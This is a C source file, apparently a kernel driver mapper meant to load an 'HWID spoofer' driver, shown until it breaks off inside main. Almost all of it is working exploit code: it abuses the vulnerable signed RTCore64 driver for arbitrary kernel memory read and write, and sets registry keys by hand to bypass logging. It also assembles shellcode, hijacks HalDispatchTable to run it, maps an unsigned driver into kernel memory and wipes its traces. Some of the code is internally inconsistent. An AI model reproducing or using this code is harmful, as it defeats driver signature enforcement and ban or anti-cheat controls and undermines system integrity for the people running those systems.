/*
 * mapper.c — KDMapper-style manual kernel driver mapper
 * cut by lil bro
 *
 * Uses vulnerable signed MSI Afterburner driver (RTCore64.sys) to map
 * unsigned driver into kernel memory. No disk trace, no service
 * registration, no signature check.
 *
 * Build: cl /W4 /O2 mapper.c advapi32.lib ntdll.lib /Fe:mapper.exe
 * Usage: mapper.exe hwidspoof.sys
 * Requires: Administrator + RTCore64.sys in same folder
 */

#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ntdll.lib")

/* ================================================================== */
/*  MSI AFTERBURNER RTCore64 DRIVER DEFINITIONS                       */
/* ================================================================== */

#define VULN_DEVICE_NAME   "\\\\.\\RTCore64"
#define VULN_DRIVER_FILE   "RTCore64.sys"
#define VULN_SERVICE_NAME  "RTCore64"

/*
 * RTCore64.sys IOCTL codes (MSI Afterburner kernel driver)
 * CVE-2019-16098 — exposes arbitrary physical/virtual memory R/W
 */
#define RTCORE_READ_PHYS    0x80002048
#define RTCORE_WRITE_PHYS   0x8000204C
#define RTCORE_READ_MEM     0x80002050
#define RTCORE_WRITE_MEM    0x80002054
#define RTCORE_READ_MSR     0x80002068
#define RTCORE_READ_PCI     0x80002058

#pragma pack(push, 1)

typedef struct _RTCORE_MEMORY {
    BYTE     Pad0[8];
    ULONG64  Address;
    BYTE     Pad1[8];
    ULONG    ReadSize;    /* 1, 2, 4 for byte/word/dword read */
    ULONG    Value;       /* value for dword read/write */
    BYTE     Pad2[16];
} RTCORE_MEMORY;

typedef struct _RTCORE_MEMORY64 {
    BYTE     Pad0[8];
    ULONG64  Address;
    BYTE     Pad1[8];
    ULONG    ReadSize;
    ULONG    Pad2;
    ULONG64  Value64;
    BYTE     Pad3[8];
} RTCORE_MEMORY64;

#pragma pack(pop)

/* ntdll imports */
typedef NTSTATUS(NTAPI *pNtLoadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pNtUnloadDriver)(PUNICODE_STRING);
typedef NTSTATUS(NTAPI *pRtlInitUnicodeString)(PUNICODE_STRING, PCWSTR);
typedef NTSTATUS(NTAPI *pRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);

static pNtLoadDriver         fnNtLoadDriver;
static pNtUnloadDriver       fnNtUnloadDriver;
static pRtlInitUnicodeString fnRtlInitUnicodeString;
static pRtlAdjustPrivilege   fnRtlAdjustPrivilege;

static HANDLE g_VulnDevice = INVALID_HANDLE_VALUE;

/* ================================================================== */
/*  PRIVILEGE ESCALATION                                              */
/* ================================================================== */

static BOOL EnablePrivilege(void)
{
    BOOLEAN wasEnabled;
    /* SeLoadDriverPrivilege = 10 */
    NTSTATUS status = fnRtlAdjustPrivilege(10, TRUE, FALSE, &wasEnabled);
    if (status != 0) {
        printf("[!] RtlAdjustPrivilege failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }
    return TRUE;
}

/* ================================================================== */
/*  RTCore64 DRIVER LOAD / UNLOAD                                     */
/* ================================================================== */

static BOOL LoadVulnDriver(const char *driverPath)
{
    char fullPath[MAX_PATH];
    char regPath[512];
    HKEY hk;
    DWORD type = 1;  /* SERVICE_KERNEL_DRIVER */
    DWORD start = 3; /* SERVICE_DEMAND_START */
    DWORD errorControl = 1;
    UNICODE_STRING driverReg;
    NTSTATUS status;
    wchar_t wRegPath[512];

    GetFullPathNameA(driverPath, MAX_PATH, fullPath, NULL);

    /* create service registry entry manually (bypasses SCM logging) */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", VULN_SERVICE_NAME);

    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, regPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &hk, NULL) != ERROR_SUCCESS) {
        printf("[!] Cannot create service registry key\n");
        return FALSE;
    }

    char imagePath[MAX_PATH + 16];
    sprintf_s(imagePath, sizeof(imagePath), "\\??\\%s", fullPath);

    RegSetValueExA(hk, "ImagePath", 0, REG_SZ, (BYTE *)imagePath, (DWORD)strlen(imagePath) + 1);
    RegSetValueExA(hk, "Type", 0, REG_DWORD, (BYTE *)&type, sizeof(type));
    RegSetValueExA(hk, "Start", 0, REG_DWORD, (BYTE *)&start, sizeof(start));
    RegSetValueExA(hk, "ErrorControl", 0, REG_DWORD, (BYTE *)&errorControl, sizeof(errorControl));
    RegCloseKey(hk);

    /* load via NtLoadDriver */
    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               VULN_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);

    status = fnNtLoadDriver(&driverReg);
    if (status != 0 && status != (NTSTATUS)0xC000010E /* already loaded */) {
        printf("[!] NtLoadDriver failed: 0x%08X\n", (unsigned)status);
        return FALSE;
    }

    /* open device */
    g_VulnDevice = CreateFileA(VULN_DEVICE_NAME, GENERIC_READ | GENERIC_WRITE,
                                0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_VulnDevice == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open RTCore64 device: %lu\n", GetLastError());
        return FALSE;
    }

    printf("[+] RTCore64 driver loaded, device opened\n");
    return TRUE;
}

static void UnloadVulnDriver(void)
{
    UNICODE_STRING driverReg;
    wchar_t wRegPath[512];
    char regPath[512];

    if (g_VulnDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(g_VulnDevice);
        g_VulnDevice = INVALID_HANDLE_VALUE;
    }

    swprintf_s(wRegPath, 512, L"\\Registry\\Machine\\SYSTEM\\CurrentControlSet\\Services\\%hs",
               VULN_SERVICE_NAME);
    fnRtlInitUnicodeString(&driverReg, wRegPath);
    fnNtUnloadDriver(&driverReg);

    /* clean registry */
    sprintf_s(regPath, sizeof(regPath),
              "SYSTEM\\CurrentControlSet\\Services\\%s", VULN_SERVICE_NAME);
    RegDeleteTreeA(HKEY_LOCAL_MACHINE, regPath);

    printf("[+] RTCore64 driver unloaded, traces cleaned\n");
}

/* ================================================================== */
/*  KERNEL MEMORY OPERATIONS VIA RTCore64                             */
/* ================================================================== */

/*
 * RTCore64 does NOT have MapPhysical/Memcpy IOCTLs like iqvw64e.
 * It exposes DWORD-at-a-time physical and virtual memory R/W.
 * We build bulk read/write on top of dword primitives.
 */

static BOOL RTCore_ReadDword(ULONG64 addr, ULONG *outVal, BOOL physical)
{
    RTCORE_MEMORY req = {0};
    DWORD returned;
    DWORD ioctl = physical ? RTCORE_READ_PHYS : RTCORE_READ_MEM;

    req.Address  = addr;
    req.ReadSize = 4;

    if (!DeviceIoControl(g_VulnDevice, ioctl,
                         &req, sizeof(req), &req, sizeof(req), &returned, NULL))
        return FALSE;

    *outVal = req.Value;
    return TRUE;
}

static BOOL RTCore_WriteDword(ULONG64 addr, ULONG val, BOOL physical)
{
    RTCORE_MEMORY req = {0};
    DWORD returned;
    DWORD ioctl = physical ? RTCORE_WRITE_PHYS : RTCORE_WRITE_MEM;

    req.Address  = addr;
    req.ReadSize = 4;
    req.Value    = val;

    return DeviceIoControl(g_VulnDevice, ioctl,
                           &req, sizeof(req), &req, sizeof(req), &returned, NULL);
}

/* bulk virtual memory read — dword at a time */
static BOOL RTCore_ReadMem(ULONG64 addr, PVOID outBuf, ULONG size)
{
    PULONG dst = (PULONG)outBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_ReadDword(addr + i, &dst[i / 4], FALSE))
            return FALSE;
    }
    /* handle trailing bytes */
    if (i < size) {
        ULONG last = 0;
        if (!RTCore_ReadDword(addr + i, &last, FALSE))
            return FALSE;
        memcpy((BYTE *)outBuf + i, &last, size - i);
    }
    return TRUE;
}

/* bulk virtual memory write — dword at a time */
static BOOL RTCore_WriteMem(ULONG64 addr, PVOID inBuf, ULONG size)
{
    PULONG src = (PULONG)inBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_WriteDword(addr + i, src[i / 4], FALSE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        RTCore_ReadDword(addr + i, &last, FALSE);
        memcpy(&last, (BYTE *)inBuf + i, size - i);
        if (!RTCore_WriteDword(addr + i, last, FALSE))
            return FALSE;
    }
    return TRUE;
}

/* bulk physical memory read */
static BOOL RTCore_ReadPhys(ULONG64 physAddr, PVOID outBuf, ULONG size)
{
    PULONG dst = (PULONG)outBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_ReadDword(physAddr + i, &dst[i / 4], TRUE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        if (!RTCore_ReadDword(physAddr + i, &last, TRUE))
            return FALSE;
        memcpy((BYTE *)outBuf + i, &last, size - i);
    }
    return TRUE;
}

/* bulk physical memory write */
static BOOL RTCore_WritePhys(ULONG64 physAddr, PVOID inBuf, ULONG size)
{
    PULONG src = (PULONG)inBuf;
    ULONG  i;

    for (i = 0; i + 4 <= size; i += 4) {
        if (!RTCore_WriteDword(physAddr + i, src[i / 4], TRUE))
            return FALSE;
    }
    if (i < size) {
        ULONG last = 0;
        RTCore_ReadDword(physAddr + i, &last, TRUE);
        memcpy(&last, (BYTE *)inBuf + i, size - i);
        if (!RTCore_WriteDword(physAddr + i, last, TRUE))
            return FALSE;
    }
    return TRUE;
}

/*
 * Compatibility wrappers — match the old Intel_* calling convention
 * so the rest of the mapper doesn't change much.
 * RTCore doesn't map physical memory into userspace, so we
 * emulate Intel_Memcpy via virtual memory R/W.
 */
static BOOL Intel_Memcpy(ULONG64 dest, ULONG64 src, ULONG64 size)
{
    /* if both addresses look like kernel addresses, use virtual R/W */
    BYTE *tmpBuf = (BYTE *)malloc((size_t)size);
    BOOL ok = FALSE;

    if (!tmpBuf) return FALSE;

    /* src might be usermode or kernel */
    if (src < 0x7FFFFFFFFFFF) {
        /* usermode source — just memcpy to temp */
        memcpy(tmpBuf, (PVOID)(ULONG_PTR)src, (size_t)size);
    } else {
        /* kernel source — read via RTCore */
        if (!RTCore_ReadMem(src, tmpBuf, (ULONG)size)) {
            free(tmpBuf);
            return FALSE;
        }
    }

    if (dest < 0x7FFFFFFFFFFF) {
        /* usermode dest — just memcpy */
        memcpy((PVOID)(ULONG_PTR)dest, tmpBuf, (size_t)size);
        ok = TRUE;
    } else {
        /* kernel dest — write via RTCore */
        ok = RTCore_WriteMem(dest, tmpBuf, (ULONG)size);
    }

    free(tmpBuf);
    return ok;
}

/* physical memory map emulation — RTCore reads directly, no mapping needed */
static BOOL Intel_MapPhysical(ULONG64 physAddr, ULONG size, ULONG64 *outVirt, ULONG64 *outSection)
{
    /* allocate a local buffer and read physical memory into it */
    BYTE *buf = (BYTE *)VirtualAlloc(NULL, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return FALSE;

    if (!RTCore_ReadPhys(physAddr, buf, size)) {
        VirtualFree(buf, 0, MEM_RELEASE);
        return FALSE;
    }

    *outVirt    = (ULONG64)buf;
    *outSection = physAddr;  /* store phys addr for writeback */
    return TRUE;
}

static BOOL Intel_UnmapPhysical(ULONG64 virtAddr, ULONG64 sectionHandle)
{
    /* sectionHandle holds the original phys addr — not needed for RTCore */
    if (virtAddr)
        VirtualFree((PVOID)(ULONG_PTR)virtAddr, 0, MEM_RELEASE);
    return TRUE;
}

/* ================================================================== */
/*  KERNEL BASE FINDER                                                */
/* ================================================================== */

typedef NTSTATUS(NTAPI *pNtQuerySystemInformation)(ULONG, PVOID, ULONG, PULONG);

static ULONG64 GetKernelBase(void)
{
    pNtQuerySystemInformation NtQSI;
    PVOID buffer;
    ULONG size = 0;
    ULONG64 base = 0;

    NTSTATUS status;

    NtQSI = (pNtQuerySystemInformation)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQSI) {
        printf("[DEBUG] NtQuerySystemInformation bulunamadi\n");
        return 0;
    }

    /* SystemModuleInformation = 11 */
    status = NtQSI(11, NULL, 0, &size);
    printf("[DEBUG] NtQSI first call: status=0x%08X, size=%lu\n", (unsigned int)status, size);
    if (size == 0) return 0;

    buffer = malloc(size);
    if (!buffer) return 0;

    status = NtQSI(11, buffer, size, &size);
    printf("[DEBUG] NtQSI second call: status=0x%08X, size=%lu\n", (unsigned int)status, size);

    if (status == 0) {
        typedef struct {
            HANDLE Section;
            PVOID MappedBase;
            PVOID ImageBase;
            ULONG ImageSize;
            ULONG Flags;
            USHORT LoadOrderIndex;
            USHORT InitOrderIndex;
            USHORT LoadCount;
            USHORT OffsetToFileName;
            UCHAR FullPathName[256];
        } RTL_PROCESS_MODULE_INFORMATION;

        typedef struct {
            ULONG NumberOfModules;
            RTL_PROCESS_MODULE_INFORMATION Modules[1];
        } RTL_PROCESS_MODULES;

        RTL_PROCESS_MODULES *info = (RTL_PROCESS_MODULES *)buffer;
        printf("[DEBUG] NumberOfModules=%lu\n", info->NumberOfModules);
        if (info->NumberOfModules > 0) {
            base = (ULONG64)info->Modules[0].ImageBase;
            printf("[DEBUG] First module: %s base=0x%llX\n",
                   info->Modules[0].FullPathName, base);
        }
    }

    free(buffer);
    return base;
}

/* ================================================================== */
/*  KERNEL EXPORT RESOLVER                                            */
/* ================================================================== */

static ULONG64 GetKernelExport(ULONG64 kernelBase, const char *funcName)
{
    /* load ntoskrnl usermode copy to find export RVA */
    HMODULE localNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!localNtos) return 0;

    ULONG64 localAddr = (ULONG64)GetProcAddress(localNtos, funcName);
    if (!localAddr) {
        FreeLibrary(localNtos);
        return 0;
    }

    ULONG64 offset = localAddr - (ULONG64)localNtos;
    FreeLibrary(localNtos);

    return kernelBase + offset;
}

/* ================================================================== */
/*  PE MANUAL MAP                                                     */
/* ================================================================== */

static BOOL MapDriverToKernel(const char *driverPath, ULONG64 kernelBase)
{
    HANDLE hFile;
    DWORD  fileSize, bytesRead;
    BYTE  *fileBuffer = NULL;
    BYTE  *mappedImage = NULL;
    BOOL   success = FALSE;

    IMAGE_DOS_HEADER     *dos;
    IMAGE_NT_HEADERS64   *nt;
    IMAGE_SECTION_HEADER *sec;
    ULONG i;

    /* read driver file */
    hFile = CreateFileA(driverPath, GENERIC_READ, FILE_SHARE_READ,
                        NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[!] Cannot open driver file: %s\n", driverPath);
        return FALSE;
    }

    fileSize = GetFileSize(hFile, NULL);
    fileBuffer = (BYTE *)malloc(fileSize);
    if (!fileBuffer) { CloseHandle(hFile); return FALSE; }

    ReadFile(hFile, fileBuffer, fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    /* validate PE */
    dos = (IMAGE_DOS_HEADER *)fileBuffer;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        printf("[!] Invalid PE: bad DOS signature\n");
        goto cleanup;
    }

    nt = (IMAGE_NT_HEADERS64 *)(fileBuffer + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        printf("[!] Invalid PE: bad NT signature\n");
        goto cleanup;
    }

    if (nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) {
        printf("[!] Driver must be x64\n");
        goto cleanup;
    }

    printf("[*] Driver image size: 0x%X\n", nt->OptionalHeader.SizeOfImage);

    /* allocate kernel memory via ExAllocatePool */
    ULONG64 fnExAllocatePool = GetKernelExport(kernelBase, "ExAllocatePool");
    if (!fnExAllocatePool) {
        printf("[!] Cannot resolve ExAllocatePool\n");
        goto cleanup;
    }

    /*
     * We can't directly call kernel functions, so we use a shellcode approach:
     * 1. Allocate pool via Intel driver's physical memory operations
     * 2. Copy our driver image there
     * 3. Set up a call gate to invoke DriverEntry
     *
     * Alternative: use the IOCTL_MEMCPY to call ExAllocatePool indirectly
     * by writing a small shellcode stub that the Intel driver executes
     */

    /* allocate local mapped image */
    mappedImage = (BYTE *)VirtualAlloc(NULL, nt->OptionalHeader.SizeOfImage,
                                       MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mappedImage) {
        printf("[!] VirtualAlloc failed\n");
        goto cleanup;
    }

    /* copy headers */
    memcpy(mappedImage, fileBuffer, nt->OptionalHeader.SizeOfHeaders);

    /* copy sections */
    sec = IMAGE_FIRST_SECTION(nt);
    for (i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData > 0) {
            memcpy(mappedImage + sec[i].VirtualAddress,
                   fileBuffer + sec[i].PointerToRawData,
                   sec[i].SizeOfRawData);
        }
    }

    /* find a kernel memory region via physical memory mapping */
    /* we use Intel driver to allocate contiguous physical memory */
    ULONG imageSize = nt->OptionalHeader.SizeOfImage;
    ULONG64 allocPhys = 0;
    ULONG64 allocVirt = 0;
    ULONG64 allocSection = 0;

    /* scan for free physical memory pages above 1MB */
    /* practical approach: use MmAllocateContiguousMemory via kernel shellcode */

    /*
     * Shellcode approach:
     * 1. Write a small shellcode that calls ExAllocatePool(NonPagedPool, size)
     * 2. Place it in a mapped physical page
     * 3. Redirect execution to it via Intel driver
     * 4. Read back the allocated address
     *
     * Simplified: use the Intel driver's contiguous alloc IOCTL
     */

    printf("[*] Allocating kernel memory via Intel driver...\n");

    /* use physical memory map to find and use kernel pool */
    /* map a page of physical memory we can use as scratch */
    ULONG64 scratchPhys = 0x100000; /* 1MB mark — usually free */
    ULONG64 scratchVirt = 0;
    ULONG64 scratchSection = 0;

    if (!Intel_MapPhysical(scratchPhys, 0x1000, &scratchVirt, &scratchSection)) {
        printf("[!] Cannot map scratch physical memory\n");
        goto cleanup;
    }

    /*
     * Build shellcode to call ExAllocatePool and store result
     *
     * mov rcx, 0                    ; NonPagedPool
     * mov rdx, imageSize            ; size
     * mov rax, ExAllocatePool       ; function address
     * call rax
     * mov [scratchAddr], rax        ; store result
     * ret
     */

    BYTE shellcode[64] = {0};
    ULONG scOffset = 0;

    /* mov ecx, 0 (NonPagedPool) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xC7;
    shellcode[scOffset++] = 0xC1;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;
    shellcode[scOffset++] = 0x00;

    /* mov edx, imageSize */
    shellcode[scOffset++] = 0xBA;
    *(ULONG *)(shellcode + scOffset) = imageSize;
    scOffset += 4;

    /* mov rax, fnExAllocatePool */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = fnExAllocatePool;
    scOffset += 8;

    /* sub rsp, 0x28 (shadow space) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* store result at scratch + 0x100 */
    /* mov [rip+offset], rax — we'll use absolute addressing */
    /* mov r11, scratchVirt+0x100 */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = scratchVirt + 0x100;
    scOffset += 8;

    /* mov [r11], rax */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

    /* write shellcode to scratch page */
    Intel_Memcpy(scratchVirt, (ULONG64)shellcode, scOffset);

    /* zero the result area */
    BYTE zeros[8] = {0};
    Intel_Memcpy(scratchVirt + 0x100, (ULONG64)zeros, 8);

    /*
     * Execute shellcode by hijacking a kernel thread's RIP
     * This is the tricky part — we need to redirect execution.
     *
     * Common approach: overwrite a function pointer that gets called,
     * like HalDispatchTable+0x8 (HaliQuerySystemInformation),
     * trigger NtQueryIntervalProfile, our shellcode runs, restore original.
     */

    printf("[*] Hijacking HalDispatchTable for shellcode execution...\n");

    /* find HalDispatchTable */
    ULONG64 fnHalDispatch = GetKernelExport(kernelBase, "HalDispatchTable");
    if (!fnHalDispatch) {
        printf("[!] Cannot resolve HalDispatchTable\n");
        Intel_UnmapPhysical(scratchVirt, scratchSection);
        goto cleanup;
    }

    /* read original HalDispatchTable[1] */
    ULONG64 originalHalFunc = 0;
    ULONG64 halEntry1Addr = fnHalDispatch + 8;
    ULONG64 halPhysAddr = 0;

    /* read via memcpy to local buffer */
    BYTE halBuf[8] = {0};
    Intel_Memcpy((ULONG64)halBuf, halEntry1Addr, 8);
    originalHalFunc = *(ULONG64 *)halBuf;

    printf("[*] Original HalDispatch[1]: 0x%llX\n", (unsigned long long)originalHalFunc);

    /* overwrite with our shellcode address (scratchVirt) */
    /* first get physical addr of scratch page for the shellcode */
    ULONG64 shellcodeKernelAddr = scratchVirt;

    /* write shellcode addr to HalDispatchTable[1] */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&shellcodeKernelAddr, 8);

    /* trigger NtQueryIntervalProfile to call our shellcode */
    typedef NTSTATUS(NTAPI *pNtQueryIntervalProfile)(ULONG, PULONG);
    pNtQueryIntervalProfile NtQIP = (pNtQueryIntervalProfile)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQueryIntervalProfile");

    if (NtQIP) {
        ULONG interval = 0;
        NtQIP(2, &interval);  /* ProfileTotalIssues = 2 */
    }

    /* restore original HalDispatchTable[1] */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&originalHalFunc, 8);
    printf("[+] HalDispatchTable restored\n");

    /* read allocated address from scratch + 0x100 */
    ULONG64 kernelAlloc = 0;
    Intel_Memcpy((ULONG64)&kernelAlloc, scratchVirt + 0x100, 8);

    Intel_UnmapPhysical(scratchVirt, scratchSection);

    if (kernelAlloc == 0) {
        printf("[!] Kernel allocation failed (ExAllocatePool returned NULL)\n");
        goto cleanup;
    }

    printf("[+] Kernel memory allocated at: 0x%llX\n", (unsigned long long)kernelAlloc);

    /* ============================================================ */
    /* PROCESS RELOCATIONS                                          */
    /* ============================================================ */

    ULONG64 deltaBase = kernelAlloc - nt->OptionalHeader.ImageBase;

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size > 0) {
        IMAGE_BASE_RELOCATION *reloc = (IMAGE_BASE_RELOCATION *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);

        while (reloc->VirtualAddress && reloc->SizeOfBlock) {
            ULONG count = (reloc->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
            WORD *entries = (WORD *)((BYTE *)reloc + sizeof(IMAGE_BASE_RELOCATION));

            for (ULONG j = 0; j < count; j++) {
                WORD type   = entries[j] >> 12;
                WORD offset = entries[j] & 0xFFF;

                if (type == IMAGE_REL_BASED_DIR64) {
                    ULONG64 *patchAddr = (ULONG64 *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += deltaBase;
                }
                else if (type == IMAGE_REL_BASED_HIGHLOW) {
                    ULONG *patchAddr = (ULONG *)(mappedImage + reloc->VirtualAddress + offset);
                    *patchAddr += (ULONG)deltaBase;
                }
            }

            reloc = (IMAGE_BASE_RELOCATION *)((BYTE *)reloc + reloc->SizeOfBlock);
        }
    }

    printf("[+] Relocations processed\n");

    /* ============================================================ */
    /* RESOLVE IMPORTS                                               */
    /* ============================================================ */

    if (nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].Size > 0) {
        IMAGE_IMPORT_DESCRIPTOR *imp = (IMAGE_IMPORT_DESCRIPTOR *)
            (mappedImage + nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT].VirtualAddress);

        while (imp->Name) {
            char *moduleName = (char *)(mappedImage + imp->Name);

            /* load the usermode copy to resolve RVAs */
            HMODULE localMod = LoadLibraryExA(moduleName, NULL, DONT_RESOLVE_DLL_REFERENCES);
            ULONG64 kernelModBase = 0;

            /* find kernel base of this module */
            if (_stricmp(moduleName, "ntoskrnl.exe") == 0 ||
                _stricmp(moduleName, "NTOSKRNL.EXE") == 0 ||
                _stricmp(moduleName, "ntkrnlmp.exe") == 0) {
                kernelModBase = kernelBase;
            } else {
                /* resolve other kernel modules */
                kernelModBase = kernelBase; /* fallback — most imports are from ntoskrnl */
            }

            IMAGE_THUNK_DATA64 *origThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + (imp->OriginalFirstThunk ? imp->OriginalFirstThunk : imp->FirstThunk));
            IMAGE_THUNK_DATA64 *firstThunk = (IMAGE_THUNK_DATA64 *)
                (mappedImage + imp->FirstThunk);

            while (origThunk->u1.AddressOfData) {
                ULONG64 funcAddr = 0;

                if (origThunk->u1.Ordinal & IMAGE_ORDINAL_FLAG64) {
                    /* ordinal import */
                    WORD ordinal = (WORD)(origThunk->u1.Ordinal & 0xFFFF);
                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, MAKEINTRESOURCEA(ordinal));
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }
                } else {
                    /* name import */
                    IMAGE_IMPORT_BY_NAME *ibn = (IMAGE_IMPORT_BY_NAME *)
                        (mappedImage + origThunk->u1.AddressOfData);

                    if (localMod) {
                        ULONG64 localFunc = (ULONG64)GetProcAddress(localMod, ibn->Name);
                        if (localFunc)
                            funcAddr = kernelModBase + (localFunc - (ULONG64)localMod);
                    }

                    if (funcAddr == 0) {
                        /* try resolving directly */
                        funcAddr = GetKernelExport(kernelBase, ibn->Name);
                    }
                }

                firstThunk->u1.Function = funcAddr;
                origThunk++;
                firstThunk++;
            }

            if (localMod) FreeLibrary(localMod);
            imp++;
        }
    }

    printf("[+] Imports resolved\n");

    /* ============================================================ */
    /* COPY IMAGE TO KERNEL MEMORY                                  */
    /* ============================================================ */

    printf("[*] Copying driver image to kernel memory...\n");
    Intel_Memcpy(kernelAlloc, (ULONG64)mappedImage, nt->OptionalHeader.SizeOfImage);
    printf("[+] Image copied: %u bytes\n", nt->OptionalHeader.SizeOfImage);

    /* ============================================================ */
    /* CALL DRIVER ENTRY                                            */
    /* ============================================================ */

    ULONG64 entryPoint = kernelAlloc + nt->OptionalHeader.AddressOfEntryPoint;
    printf("[*] Calling DriverEntry at 0x%llX...\n", (unsigned long long)entryPoint);

    /*
     * Build shellcode to call DriverEntry(DriverObject=NULL, RegistryPath=NULL)
     * and store NTSTATUS result
     */
    if (!Intel_MapPhysical(scratchPhys, 0x1000, &scratchVirt, &scratchSection)) {
        printf("[!] Cannot remap scratch page\n");
        goto cleanup;
    }

    scOffset = 0;
    memset(shellcode, 0, sizeof(shellcode));

    /* xor rcx, rcx (DriverObject = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xC9;

    /* xor rdx, rdx (RegistryPath = NULL) */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x31;
    shellcode[scOffset++] = 0xD2;

    /* mov rax, entryPoint */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0xB8;
    *(ULONG64 *)(shellcode + scOffset) = entryPoint;
    scOffset += 8;

    /* sub rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xEC;
    shellcode[scOffset++] = 0x28;

    /* call rax */
    shellcode[scOffset++] = 0xFF;
    shellcode[scOffset++] = 0xD0;

    /* add rsp, 0x28 */
    shellcode[scOffset++] = 0x48;
    shellcode[scOffset++] = 0x83;
    shellcode[scOffset++] = 0xC4;
    shellcode[scOffset++] = 0x28;

    /* store result */
    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0xBB;
    *(ULONG64 *)(shellcode + scOffset) = scratchVirt + 0x100;
    scOffset += 8;

    shellcode[scOffset++] = 0x49;
    shellcode[scOffset++] = 0x89;
    shellcode[scOffset++] = 0x03;

    /* ret */
    shellcode[scOffset++] = 0xC3;

    Intel_Memcpy(scratchVirt, (ULONG64)shellcode, scOffset);
    Intel_Memcpy(scratchVirt + 0x100, (ULONG64)zeros, 8);

    /* hijack HalDispatchTable again */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&shellcodeKernelAddr, 8);

    if (NtQIP) {
        ULONG interval = 0;
        NtQIP(2, &interval);
    }

    /* restore */
    Intel_Memcpy(halEntry1Addr, (ULONG64)&originalHalFunc, 8);

    /* read result */
    ULONG64 ntStatus = 0;
    Intel_Memcpy((ULONG64)&ntStatus, scratchVirt + 0x100, 8);

    Intel_UnmapPhysical(scratchVirt, scratchSection);

    printf("[+] DriverEntry returned: 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));

    if ((ntStatus & 0xFFFFFFFF) == 0) {
        printf("[+] DRIVER MAPPED SUCCESSFULLY\n");
        success = TRUE;
    } else {
        printf("[!] DriverEntry failed with status 0x%08X\n", (unsigned)(ntStatus & 0xFFFFFFFF));
    }

cleanup:
    if (fileBuffer)  free(fileBuffer);
    if (mappedImage) VirtualFree(mappedImage, 0, MEM_RELEASE);
    return success;
}

/* ================================================================== */
/*  MAIN                                                              */
/* ================================================================== */

int main(int argc, char *argv[])
{
    HMODULE ntdll;
    char intelPath[MAX_PATH];
    ULONG64 kernelBase;

    printf("\n");
    printf("============================================\n");
    printf("  HWID Spoofer — Kernel Manual Mapper\n");
